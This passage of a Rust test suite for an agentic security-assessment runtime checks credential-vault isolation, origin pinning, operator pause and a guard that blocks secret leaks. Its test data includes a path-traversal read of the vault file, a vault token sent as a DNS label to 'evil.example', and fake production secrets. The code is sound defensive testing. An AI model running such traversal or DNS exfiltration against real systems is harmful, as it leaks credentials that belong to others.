        &[flask_csrf_cookie.into()],
        "<html><title>Superset</title></html>",
        Some(&art.hash),
    );
    assert!(
        store.read_arc().unwrap().primitives.is_empty(),
        "Flask itsdangerous eyJ... CSRF cookie on GET /login/ must never be mistaken for an auth JWT"
    );

    // 3. Genuine login (`POST /api/v1/security/login` -> `200 {"access_token":"..."}` + real JWT cookie)
    //    DOES mint `auto-prim-auth-*` with `verified: false` (#91 Item 1), and once invalidated (#91 Item 3),
    //    subsequent traffic to the same host NEVER re-mints it!
    let real_jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImV4cCI6MTkwMDAwMDAwMH0.signature_bytes_123456";
    harvest_http_telemetry(
        &store,
        ActorRole::Worker,
        "worker-1",
        "POST",
        "https://58.34.165.76/api/v1/security/login",
        200,
        &BTreeMap::new(),
        &[format!("access_token={real_jwt}; HttpOnly; Path=/")],
        r#"{"access_token":"ok"}"#,
        Some(&art.hash),
    );
    let st_minted = store.read_arc().unwrap();
    let minted = &st_minted.primitives["auto-prim-auth-58-34-165-76"];
    assert!(
        !minted.verified && !minted.invalidated,
        "passive telemetry auth_session must default to verified=false (#91 Item 1)"
    );
    drop(st_minted);

    store
        .invalidate_primitive(
            ActorRole::Worker,
            "worker-1",
            "auto-prim-auth-58-34-165-76",
            "Revoked test session",
            [art.hash.clone()].into(),
        )
        .unwrap();
    let rev_after_invalidate = store.read_arc().unwrap().revision;
    harvest_http_telemetry(
        &store,
        ActorRole::Worker,
        "worker-1",
        "POST",
        "https://58.34.165.76/api/v1/security/login",
        200,
        &BTreeMap::new(),
        &[format!("access_token={real_jwt}; HttpOnly; Path=/")],
        r#"{"access_token":"ok"}"#,
        Some(&art.hash),
    );
    let st_after_retry = store.read_arc().unwrap();
    assert_eq!(
        st_after_retry.revision,
        rev_after_retry_expected(rev_after_invalidate),
        "invalidated auto-prim-auth-* must never be re-minted by subsequent telemetry (#91 Item 3)"
    );
    assert!(st_after_retry.primitives["auto-prim-auth-58-34-165-76"].invalidated);
}

fn rev_after_retry_expected(r: u64) -> u64 {
    r
}

#[tokio::test]
async fn slice_a1_vault_isolation_legacy_migration_origin_pinning_intel_leak_guard_and_verifier_guards()
 {
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    // Origin A: echoes Authorization header so we verify vault credential injection!
    let listener_a = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr_a = listener_a.local_addr().unwrap();
    let origin_a = format!("http://{addr_a}");
    let hits_a = Arc::new(AtomicUsize::new(0));
    let hits_a_srv = Arc::clone(&hits_a);
    let srv_a = tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = listener_a.accept().await else {
                break;
            };
            let h = Arc::clone(&hits_a_srv);
            tokio::spawn(async move {
                h.fetch_add(1, Ordering::SeqCst);
                let mut buf = [0u8; 4096];
                let n = s.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]).to_string();
                let saw_auth = req
                    .lines()
                    .find(|l| l.to_ascii_lowercase().starts_with("authorization:"))
                    .unwrap_or("none")
                    .trim()
                    .to_string();
                let body = format!("ORIGIN_A_OK|{saw_auth}");
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = s.write_all(resp.as_bytes()).await;
            });
        }
    });

    // Origin B: distinct in-scope origin (`:port_b`) whose packet counter MUST stay 0 on cross-origin profile use!
    let listener_b = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr_b = listener_b.local_addr().unwrap();
    let origin_b = format!("http://{addr_b}");
    let hits_b = Arc::new(AtomicUsize::new(0));
    let hits_b_srv = Arc::clone(&hits_b);
    let srv_b = tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = listener_b.accept().await else {
                break;
            };
            hits_b_srv.fetch_add(1, Ordering::SeqCst);
            let _ = s
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")
                .await;
        }
    });

    // Intel standin server: counts packets so we verify vault secrets never leave the box!
    let listener_intel = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let intel_addr = listener_intel.local_addr().unwrap();
    let intel_standin = format!("http://{intel_addr}");
    let intel_hits = Arc::new(AtomicUsize::new(0));
    let intel_hits_srv = Arc::clone(&intel_hits);
    let srv_intel = tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = listener_intel.accept().await else {
                break;
            };
            intel_hits_srv.fetch_add(1, Ordering::SeqCst);
            let mut buf = [0u8; 4096];
            let _ = s.read(&mut buf).await;
            let body = r#"{"vulns":[{"id":"GHSA-9999-8888-7777","summary":"Public advisory"}]}"#;
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
            let _ = s.write_all(resp.as_bytes()).await;
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let case_dir = temp.path().join("case-vault-95");
    let store = CaseStore::new(&case_dir);
    let mut pol = BoundaryPolicy::authorized_assessment_default();
    pol.web_intel = holmes_kernel::WebIntelPolicy {
        enabled: true,
        allow_local_exec_after_intel: false,
        ..Default::default()
    };
    store
        .open_case(
            "case-vault-95",
            "Verify #95 vault isolation, origin pinning, #94 scoped taint, and #84 verifier guards",
            vec![
                TargetSpec::WebOrigin {
                    origin: origin_a.clone(),
                    notes: None,
                },
                TargetSpec::WebOrigin {
                    origin: origin_b.clone(),
                    notes: None,
                },
            ],
            pol,
        )
        .unwrap();

    // 1. Seed legacy cleartext `workspace/auth_profiles.json` BEFORE initializing RuntimeBroker!
    let ws_dir = store.workspace_dir();
    fs::create_dir_all(&ws_dir).unwrap();
    let legacy_cleartext = serde_json::json!([{
        "id": "portal_user",
        "role": "portal_user",
        "allowed_origins": [origin_a.clone()],
        "header_name": "Authorization",
        "header_value": "Bearer S3cretVaultTok999",
        "username": "alice@corp.test",
        "secret": "MyVaultLoginPass777",
        "verified": true,
        "headers": {
            "X-Tenant-Route": "acme-west"
        }
    }]);
    fs::write(
        ws_dir.join("auth_profiles.json"),
        serde_json::to_vec_pretty(&legacy_cleartext).unwrap(),
    )
    .unwrap();

    let (tx, _) = broadcast::channel::<RuntimeEvent>(128);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    for host in ["api.osv.dev", "api.github.com", "services.nvd.nist.gov"] {
        broker.set_web_intel_test_endpoint(host, &intel_standin);
    }

    // Verify `vault/auth_profiles.json` exists with 0700 / 0600 Unix permissions & holds real secrets!
    let vault_path = store.vault_auth_profiles_path();
    assert!(vault_path.is_file());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let dir_mode = fs::metadata(store.vault_dir())
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        let file_mode = fs::metadata(&vault_path).unwrap().permissions().mode() & 0o777;
        assert_eq!(dir_mode, 0o700, "vault dir must be 0700, got {dir_mode:o}");
        assert_eq!(
            file_mode, 0o600,
            "vault file must be 0600, got {file_mode:o}"
        );
    }
    let raw_vault = fs::read_to_string(&vault_path).unwrap();
    assert!(raw_vault.contains("S3cretVaultTok999") && raw_vault.contains("MyVaultLoginPass777"));

    // Verify `fs_read("auth_profiles.json")` AND `exec_shell("cat auth_profiles.json")` see ZERO cleartext secrets!
    let projected = broker.fs_read("auth_profiles.json", None, None).unwrap();
    assert!(!projected.contains("S3cretVaultTok999"), "{projected}");
    assert!(!projected.contains("MyVaultLoginPass777"), "{projected}");
    assert!(!projected.contains("alice@corp.test"), "{projected}");
    let proj_val: serde_json::Value = serde_json::from_str(&projected).unwrap();
    assert_eq!(proj_val[0]["role"], "portal_user");
    assert_eq!(proj_val[0]["auth_kind"], "bearer");
    assert_eq!(proj_val[0]["has_login_credentials"], true);
    assert_eq!(proj_val[0]["username_hint"], "al***@corp.test");
    assert_eq!(proj_val[0]["headers"]["X-Tenant-Route"], "acme-west");

    let sh_cat = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-clean",
            ShellExecRequest {
                command: "cat".into(),
                args: vec!["auth_profiles.json".into()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 5,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert!(!sh_cat.stdout_preview.contains("S3cretVaultTok999"));
    assert!(!sh_cat.stdout_preview.contains("MyVaultLoginPass777"));

    // Direct shell attempt to read `../vault/auth_profiles.json` MUST be strictly Denied!
    let sh_escape = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-clean",
            ShellExecRequest {
                command: "cat".into(),
                args: vec!["../vault/auth_profiles.json".into()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 5,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap_err();
    assert!(
        matches!(sh_escape, RuntimeError::Denied(_)),
        "{sh_escape:?}"
    );

    // 2. HTTP Origin Pinning: allowed on `origin_a`, strictly blocked with 0 packets sent on `origin_b`!
    let ok_a = broker
        .http_request(
            ActorRole::Worker,
            "worker-clean",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin_a}/api/me"),
                auth_role: Some("portal_user".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert!(
        ok_a.body_preview.contains("Bearer S3cretVaultTok999"),
        "Origin A must receive injected vault token: {}",
        ok_a.body_preview
    );

    let cross_err = broker
        .http_request(
            ActorRole::Worker,
            "worker-clean",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin_b}/api/me"),
                auth_role: Some("portal_user".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap_err();
    assert!(
        matches!(cross_err, RuntimeError::Denied(ref m) if m.contains("Origin-Pinning") || m.contains("Origin Pinning")),
        "{cross_err:?}"
    );
    assert_eq!(
        hits_b.load(Ordering::SeqCst),
        0,
        "Cross-origin HTTP request must be blocked pre-flight with 0 network packets sent to origin_b!"
    );

    // 3. #90 + #95: Vault `secret` & `header_value` are blocked by `web_search` IntelGuard with 0 packets sent!
    for leaked_q in ["MyVaultLoginPass777", "S3cretVaultTok999"] {
        let leak_err = broker
            .web_intel_free_key_search(
                ActorRole::Worker,
                "worker-1",
                &StructuredIntelQuery {
                    query: format!("pkg-{leaked_q} 1.0.0"),
                    ecosystem: Some("PyPI".into()),
                    package: Some(format!("pkg-{leaked_q}")),
                    version: Some("1.0.0".into()),
                    cve_id: None,
                },
                Some("intent-intel"),
                None,
            )
            .await
            .unwrap_err();
        assert!(matches!(leak_err, RuntimeError::Denied(_)), "{leak_err:?}");
    }
    assert_eq!(
        intel_hits.load(Ordering::SeqCst),
        0,
        "IntelGuard must block vault secret exfiltration before opening any outbound socket!"
    );

    // 4. #94 Scoped Intel Exec Gate: `worker-1` on `intent-intel` ingests clean advisory -> blocked on shell_exec,
    //    while `worker-2` on `intent-clean` remains 100% unblocked!
    let clean_intel = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &StructuredIntelQuery {
                query: "Werkzeug 3.0.1".into(),
                ecosystem: Some("PyPI".into()),
                package: Some("Werkzeug".into()),
                version: Some("3.0.1".into()),
                cve_id: None,
            },
            Some("intent-intel"),
            None,
        )
        .await
        .unwrap();
    assert!(clean_intel.get("artifact_hash").is_some(), "{clean_intel}");

    let w1_blocked = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                command: "echo".into(),
                args: vec!["blocked".into()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 5,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: Some("intent-intel".into()),
                session_slot: None,
            },
        )
        .await
        .unwrap_err();
    assert!(
        matches!(w1_blocked, RuntimeError::Denied(ref m) if m.contains("allow_local_exec_after_intel")),
        "{w1_blocked:?}"
    );

    let w2_ok = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-2",
            ShellExecRequest {
                command: "echo".into(),
                args: vec!["worker2-unblocked".into()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 5,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: Some("intent-clean".into()),
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(w2_ok.exit_code, Some(0));
    assert!(w2_ok.stdout_preview.contains("worker2-unblocked"));

    // 5. #84 Review #2 & #6 in RuntimeBroker:
    //    - Instance verification on Candidate parent does NOT escalate severity;
    //    - Instance verification on Verified Info parent with Critical instance clamps to +1 (Low);
    //    - Background verification refuses live traffic when Case is Paused!
    let spec_v = VerificationSpec::HttpReplay {
        method: "GET".into(),
        url: format!("{origin_a}/check"),
        headers: BTreeMap::new(),
        body: None,
        expect_status: Some(200),
        expect_body_contains: Some("ORIGIN_A_OK".into()),
        expect_header_contains: None,
        negative_control_url: None,
        negative_control_method: None,
        negative_control_headers: BTreeMap::new(),
        negative_control_body: None,
        negative_control_must_not_contain: None,
        negative_control_must_not_contain_header: None,
        object_id_location: None,
        sentinel_object_id: None,
    };
    store
        .propose_finding(
            ActorRole::Worker,
            "worker-2",
            Finding {
                id: "f-rt-sev".into(),
                title: "Info header issue".into(),
                class: FindingClass::WebApi,
                severity_candidate: SeverityCandidate::Info,
                cwe: None,
                target: format!("{origin_a}/check"),
                summary: "s".into(),
                impact: "i".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [ok_a.artifact_hash.clone()].into(),
                verification: spec_v.clone(),
                status: FindingStatus::Candidate,
                proposed_by: "worker-2".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::OriginConfig,
                root_cause_key: Some(format!("origin://{origin_a}#hdr-issue")),
                appends_to: None,
                base_severity_candidate: None,
                instances: vec![holmes_kernel::FindingInstance {
                    id: "inst-crit-1".into(),
                    location: format!("GET {origin_a}/check-1"),
                    symptom: "crit claim".into(),
                    artifact_hashes: [ok_a.artifact_hash.clone()].into(),
                    verification: Some(spec_v.clone()),
                    status: holmes_kernel::InstanceVerificationStatus::Unverified,
                    severity_candidate: Some(SeverityCandidate::Critical),
                    proposed_by: "worker-2".into(),
                    proposed_at_revision: 0,
                    proposed_at_ms: 0,
                    verifications: Vec::new(),
                }],
            },
        )
        .unwrap();

    // Candidate parent: verifying child instance MUST NOT escalate Candidate parent!
    let r_inst1 = broker
        .run_instance_verification("v-rt-1", None, "f-rt-sev", "inst-crit-1")
        .await
        .unwrap();
    assert_eq!(r_inst1.outcome, VerificationOutcome::Verified);
    assert_eq!(
        store.read_arc().unwrap().findings["f-rt-sev"].severity_candidate,
        SeverityCandidate::Info
    );

    // Verify parent (`Info`), append second `Critical` instance, verify it -> clamps to `Low` (+1)!
    broker
        .run_verification("v-rt-1", None, "f-rt-sev")
        .await
        .unwrap();
    store
        .append_finding_instance(
            ActorRole::Worker,
            "worker-2",
            "f-rt-sev",
            holmes_kernel::FindingInstance {
                id: "inst-crit-2".into(),
                location: format!("GET {origin_a}/check-2"),
                symptom: "crit claim 2".into(),
                artifact_hashes: [ok_a.artifact_hash.clone()].into(),
                verification: Some(spec_v),
                status: holmes_kernel::InstanceVerificationStatus::Unverified,
                severity_candidate: Some(SeverityCandidate::Critical),
                proposed_by: "worker-2".into(),
                proposed_at_revision: 0,
                proposed_at_ms: 0,
                verifications: Vec::new(),
            },
        )
        .unwrap();
    broker
        .run_instance_verification("v-rt-2", None, "f-rt-sev", "inst-crit-2")
        .await
        .unwrap();
    assert_eq!(
        store.read_arc().unwrap().findings["f-rt-sev"].severity_candidate,
        SeverityCandidate::Low,
        "Verifier instance escalation on Info parent must clamp to +1 rank (Low)"
    );

    // Pause Case -> background verification refuses with 0 new network hits!
    let rev = store.read_arc().unwrap().revision;
    store
        .append_event(
            rev,
            ActorRole::Operator,
            "operator",
            holmes_kernel::Event::CasePaused {
                reason: "operator pause".into(),
            },
        )
        .unwrap();
    let hits_before_pause_bg = hits_a.load(Ordering::SeqCst);
    let bg_err = broker
        .run_background_verification("v-bg", None, "f-rt-sev")
        .await
        .unwrap_err();
    assert!(matches!(bg_err, RuntimeError::Denied(_)), "{bg_err:?}");
    let bg_inst_err = broker
        .run_background_instance_verification("v-bg", None, "f-rt-sev", "inst-crit-2")
        .await
        .unwrap_err();
    assert!(
        matches!(bg_inst_err, RuntimeError::Denied(_)),
        "{bg_inst_err:?}"
    );
    assert_eq!(hits_a.load(Ordering::SeqCst), hits_before_pause_bg);

    srv_a.abort();
    srv_b.abort();
    srv_intel.abort();
}

// ===========================================================================
// Slice A2 Part 1: #94 Runtime Primitives & Baseline Guards + #95 Step 3 Traffic Index & HAR Import
// ===========================================================================

#[tokio::test]
async fn slice_a2_runtime_octet_stream_env_utf8_and_blind_judge() {
    use crate::{BlindJudgeDecision, BlindJudgePacket, BlindJudgeVerdict, SemanticTruthJudge};
    use std::sync::atomic::{AtomicBool, Ordering};

    let env_cleartext = "APP_ENV=production\nDB_PASSWORD=super_secret_prod_db_pw\nAWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\n";
    let mut bom_env_bytes = vec![0xEF, 0xBB, 0xBF];
    bom_env_bytes.extend_from_slice(env_cleartext.as_bytes());
    let elf_bytes: Vec<u8> = vec![0x7f, b'E', b'L', b'F', 0x02, 0x01, 0x01, 0x00, 0x00, 0xff];

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let bom_clone = bom_env_bytes.clone();
    let elf_clone = elf_bytes.clone();
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            let bom_body = bom_clone.clone();
            let bin_body = elf_clone.clone();
            tokio::spawn(async move {
                let mut buf = [0u8; 2048];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                let req_line = String::from_utf8_lossy(&buf[..n])
                    .lines()
                    .next()
                    .unwrap_or("")
                    .to_string();
                let path = req_line.split_whitespace().nth(1).unwrap_or("/");
                let payload = if path.starts_with("/.env") {
                    bom_body
                } else {
                    bin_body
                };
                let hdr = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                    payload.len()
                );
                let _ = stream.write_all(hdr.as_bytes()).await;
                let _ = stream.write_all(&payload).await;
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let store = CaseStore::new(temp.path().join("case-octet-env"));
    let origin = format!("http://127.0.0.1:{port}");
    store
        .open_case(
            "case-octet-env",
            "octet-stream UTF-8 .env inspection",
            vec![TargetSpec::WebOrigin {
                origin: origin.clone(),
                notes: None,
            }],
            BoundaryPolicy::authorized_assessment_default(),
        )
        .unwrap();
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();

    // 1. Nginx-style `application/octet-stream` `/.env` with UTF-8 BOM preserves full cleartext!
    let env_resp = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/.env"),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert!(
        !env_resp.is_binary,
        "valid UTF-8 /.env served as application/octet-stream must NOT be flagged binary"
    );
    assert!(!env_resp.body_preview.starts_with('\u{feff}'));
    assert!(
        env_resp
            .body_preview
            .contains("DB_PASSWORD=super_secret_prod_db_pw")
    );

    let art_bytes = store.read_artifact(&env_resp.artifact_hash).unwrap();
    let art_json: serde_json::Value = serde_json::from_slice(&art_bytes).unwrap();
    assert_eq!(art_json["response"]["is_binary"], false);
    assert_eq!(
        art_json["response"]["body"].as_str().unwrap(),
        env_cleartext
    );

    // 2. True binary ELF served as `application/octet-stream` still flags `is_binary = true`.
    let bin_resp = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/agent.bin"),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert!(bin_resp.is_binary);

    // 3. Tier-1 & Tier-2 Blind Judge (`verify_finding`) inspect `.env` cleartext directly!
    struct EnvCleartextJudge {
        saw_cleartext: Arc<AtomicBool>,
    }
    impl SemanticTruthJudge for EnvCleartextJudge {
        fn judge_model_label(&self) -> String {
            "mock-blind-judge".into()
        }
        fn judge<'a>(
            &'a self,
            packet: &'a BlindJudgePacket,
        ) -> std::pin::Pin<
            Box<dyn std::future::Future<Output = crate::Result<BlindJudgeDecision>> + Send + 'a>,
        > {
            Box::pin(async move {
                let body = packet
                    .tier1_wire_evidence
                    .first()
                    .and_then(|v| v.pointer("/response/body"))
                    .and_then(|v| v.as_str())
                    .unwrap_or("");
                if body.contains("DB_PASSWORD=super_secret_prod_db_pw")
                    && !body.contains("[BINARY RESPONSE")
                {
                    self.saw_cleartext.store(true, Ordering::SeqCst);
                    Ok(BlindJudgeDecision {
                        verdict: BlindJudgeVerdict::Verified,
                        reason: "Confirmed production credentials in /.env cleartext".into(),
                        repair_hint: None,
                    })
                } else {
                    Ok(BlindJudgeDecision {
                        verdict: BlindJudgeVerdict::Falsified,
                        reason: format!("Missing cleartext in body: {body}"),
                        repair_hint: None,
                    })
                }
            })
        }
    }

    let saw_cleartext = Arc::new(AtomicBool::new(false));
    broker.set_semantic_judge(Some(Arc::new(EnvCleartextJudge {
        saw_cleartext: Arc::clone(&saw_cleartext),
    })));

    store
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            Finding {
                id: "f-env-octet".into(),
                title: "Exposed production .env".into(),
                class: FindingClass::SensitiveDataExposure,
                severity_candidate: SeverityCandidate::High,
                cwe: Some("CWE-200".into()),
                target: format!("{origin}/.env"),
                summary: "Exposed .env".into(),
                impact: "Credential disclosure".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [env_resp.artifact_hash.clone()].into(),
                verification: VerificationSpec::HttpReplay {
                    method: "GET".into(),
                    url: format!("{origin}/.env"),
                    headers: BTreeMap::new(),
                    body: None,
                    expect_status: Some(200),
                    expect_body_contains: Some("DB_PASSWORD=super_secret_prod_db_pw".into()),
                    expect_header_contains: None,
                    negative_control_url: None,
                    negative_control_method: None,
                    negative_control_headers: BTreeMap::new(),
                    negative_control_body: None,
                    negative_control_must_not_contain: None,
                    negative_control_must_not_contain_header: None,
                    object_id_location: None,
                    sentinel_object_id: None,
                },
                status: FindingStatus::Candidate,
                proposed_by: "worker-1".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::OriginConfig,
                root_cause_key: Some(format!("origin://{origin}#dotenv")),
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
            },
        )
        .unwrap();

    let receipt = broker
        .run_verification("verifier-env", None, "f-env-octet")
        .await
        .unwrap();
    assert_eq!(
        receipt.outcome,
        VerificationOutcome::Verified,
        "{receipt:?}"
    );
    assert!(saw_cleartext.load(Ordering::SeqCst));

    srv.abort();
}

#[tokio::test]
async fn slice_a2_runtime_dns_lookup_doh_canary_dangling_cname_intel_guard_and_circuit_breaker() {
    use crate::DnsLookupRequest;
    use std::sync::atomic::{AtomicUsize, Ordering};

    // 1. Loopback JSON DoH stand-in serving records, wildcard canary, and dangling CNAME.
    let doh_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let doh_port = doh_listener.local_addr().unwrap().port();
    let doh_queries: Arc<std::sync::Mutex<Vec<String>>> =
        Arc::new(std::sync::Mutex::new(Vec::new()));
    let doh_queries_srv = Arc::clone(&doh_queries);
    let doh_srv = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = doh_listener.accept().await else {
                break;
            };
            let qlog = Arc::clone(&doh_queries_srv);
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                let req_line = String::from_utf8_lossy(&buf[..n])
                    .lines()
                    .next()
                    .unwrap_or("")
                    .to_string();
                let target_uri = req_line.split_whitespace().nth(1).unwrap_or("/");
                let full = format!("http://127.0.0.1{target_uri}");
                let parsed = url::Url::parse(&full).unwrap();
                let mut qname = String::new();
                let mut qtype = String::new();
                for (k, v) in parsed.query_pairs() {
                    if k == "name" {
                        qname = v.to_ascii_lowercase();
                    } else if k == "type" {
                        qtype = v.to_ascii_uppercase();
                    }
                }
                qlog.lock().unwrap().push(format!("{qname}:{qtype}"));

                let body_json = if qname == "api.wild.example" && qtype == "A" {
                    serde_json::json!({
                        "Status": 0,
                        "Answer": [{ "name": "api.wild.example.", "type": 1, "TTL": 120, "data": "198.51.100.42" }]
                    })
                } else if qname == "api.wild.example" && qtype == "TXT" {
                    serde_json::json!({
                        "Status": 0,
                        "Answer": [{ "name": "api.wild.example.", "type": 16, "TTL": 300, "data": "\"v=spf1 -all\"" }]
                    })
                } else if qname.ends_with(".wild.example") && qtype == "A" {
                    // Wildcard *.wild.example -> 198.51.100.99
                    serde_json::json!({
                        "Status": 0,
                        "Answer": [{ "name": format!("{qname}."), "type": 1, "TTL": 60, "data": "198.51.100.99" }]
                    })
                } else if qname == "legacy.clean.example" && (qtype == "CNAME" || qtype == "A") {
                    serde_json::json!({
                        "Status": 3,
                        "Answer": [{ "name": "legacy.clean.example.", "type": 5, "TTL": 300, "data": "unclaimed-app.azurewebsites.net." }]
                    })
                } else {
                    serde_json::json!({ "Status": 3 })
                };
                let body = body_json.to_string();
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/dns-json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            });
        }
    });

    // 2. Blackhole upstream proxy for testing OSINT host transport circuit breaker.
    let bh_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let bh_port = bh_listener.local_addr().unwrap().port();
    let bh_accepts = Arc::new(AtomicUsize::new(0));
    let bh_accepts_srv = Arc::clone(&bh_accepts);
    let bh_srv = tokio::spawn(async move {
        loop {
            let Ok((stream, _)) = bh_listener.accept().await else {
                break;
            };
            bh_accepts_srv.fetch_add(1, Ordering::SeqCst);
            tokio::spawn(async move {
                let _hold = stream;
                tokio::time::sleep(Duration::from_secs(10)).await;
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let store = CaseStore::new(temp.path().join("case-dns"));
    let mut policy = BoundaryPolicy::authorized_assessment_default();
    assert!(
        policy
            .osint_allowed_hosts
            .iter()
            .any(|h| h == "dns.alidns.com")
    );
    assert!(policy.osint_allowed_hosts.iter().any(|h| h == "doh.pub"));
    policy.upstream_proxy = Some(format!("http://127.0.0.1:{bh_port}"));

    store
        .open_case(
            "case-dns",
            "DNS DoH + IntelGuard + OSINT circuit breaker",
            vec![
                TargetSpec::DomainWildcard {
                    pattern: "*.wild.example".into(),
                    exclude_hosts: Vec::new(),
                    notes: None,
                },
                TargetSpec::DomainWildcard {
                    pattern: "*.clean.example".into(),
                    exclude_hosts: Vec::new(),
                    notes: None,
                },
            ],
            policy,
        )
        .unwrap();

    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    broker.set_web_intel_test_endpoint("dns.alidns.com", &format!("http://127.0.0.1:{doh_port}"));

    // Seed vault secret and verify `IntelGuard` blocks secret exfiltration via DNS labels!
    broker
        .write_vault_auth_profiles(
            ActorRole::Operator,
            "operator",
            r#"[{"role":"vip","origins":["https://api.wild.example"],"headers":{"Authorization":"Bearer SuperVaultSecretToken7788"}}]"#,
            true,
        )
        .unwrap();

    let leak_err = broker
        .dns_lookup(
            ActorRole::Worker,
            "worker-1",
            DnsLookupRequest {
                names: vec!["supervaultsecrettoken7788.evil.example".into()],
                ..Default::default()
            },
        )
        .await
        .unwrap_err();
    assert!(
        matches!(&leak_err, RuntimeError::Denied(msg) if msg.contains("credential")),
        "expected IntelGuard credential denial, got: {leak_err:?}"
    );
    assert!(
        doh_queries.lock().unwrap().is_empty(),
        "exfiltration attempt must be blocked before touching DoH"
    );

    // Legitimate in-scope domain lookup resolves records + wildcard canary + dangling CNAME!
    let dns_res = broker
        .dns_lookup(
            ActorRole::Worker,
            "worker-1",
            DnsLookupRequest {
                names: vec![
                    "api.wild.example".into(),
                    "shadow.wild.example".into(),
                    "legacy.clean.example".into(),
                ],
                record_types: vec!["A".into(), "AAAA".into(), "CNAME".into(), "TXT".into()],
                wildcard_check: true,
                intent_id: None,
            },
        )
        .await
        .unwrap();

    assert_eq!(dns_res.resolver_used, "doh:dns.alidns.com");
    assert!(dns_res.wildcard_detected);
    assert_eq!(dns_res.wildcard_ips, vec!["198.51.100.99".to_string()]);

    let api_entry = dns_res
        .names
        .iter()
        .find(|n| n.name == "api.wild.example")
        .unwrap();
    assert_eq!(api_entry.ips, vec!["198.51.100.42".to_string()]);
    assert!(!api_entry.wildcard_filtered);
    assert!(
        api_entry
            .records
            .iter()
            .any(|r| r.record_type == "TXT" && r.data.contains("v=spf1"))
    );

    let shadow_entry = dns_res
        .names
        .iter()
        .find(|n| n.name == "shadow.wild.example")
        .unwrap();
    assert!(
        shadow_entry.wildcard_filtered,
        "subdomain resolving solely to wildcard canary IP must be flagged wildcard_filtered"
    );

    assert_eq!(dns_res.dangling_cnames.len(), 1);
    assert_eq!(dns_res.dangling_cnames[0].name, "legacy.clean.example");
    assert_eq!(
        dns_res.dangling_cnames[0].cname_target,
